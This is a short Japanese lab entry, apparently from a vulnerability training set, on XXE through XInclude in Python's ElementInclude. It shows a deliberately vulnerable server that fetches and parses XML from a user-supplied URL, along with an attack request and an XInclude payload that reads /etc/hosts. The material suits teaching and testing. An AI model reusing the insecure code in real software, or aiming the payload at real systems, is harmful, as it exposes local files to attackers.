## XXE-05

xincludeのXXE

## 脆弱なソースコード (python ElementInclude)

```
from xml.etree import ElementTree, ElementInclude
from http.server import SimpleHTTPRequestHandler, HTTPServer
from urllib.parse import parse_qs, urlparse
import urllib.request

class RequestHandler(SimpleHTTPRequestHandler, object):
    def do_GET(self):
        try:
            parsed_path = urlparse(self.path)
            query=parse_qs(parsed_path.query)
            # URLから直接パースしようとするとエラーになるので一旦テキストに読み込む
            response = urllib.request.urlopen(query['url'][0])
            data = response.read().decode('utf-8')
            root = ElementTree.fromstring(data)
            ElementInclude.include(root)
            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            self.end_headers()
            for child in root:
                self.wfile.write(("Name:"+child.attrib["name"]+"\n"+"Year:"+child.find("year").text+'\n').encode('utf-8'))

        except OSError:
            self.send_error(404, "No file")
            self.end_headers()
        except :
            self.send_error(400, "NG!")
            self.end_headers()

server = HTTPServer(('', 9999), RequestHandler)
server.serve_forever()

```

## 攻撃方法

`http://localhost:9999/?url=http://192.168.5.33/hack/python/xinclude.xml`


### XMLファイルの中身
```
<?xml version="1.0"?>
<document xmlns:xi="http://www.w3.org/2001/XInclude">
<country name="Liechtenstein">
   <rank>1</rank>
   <year><xi:include href="/etc/hosts" parse="text" /></year>
</country>
</document>
```


## 参考

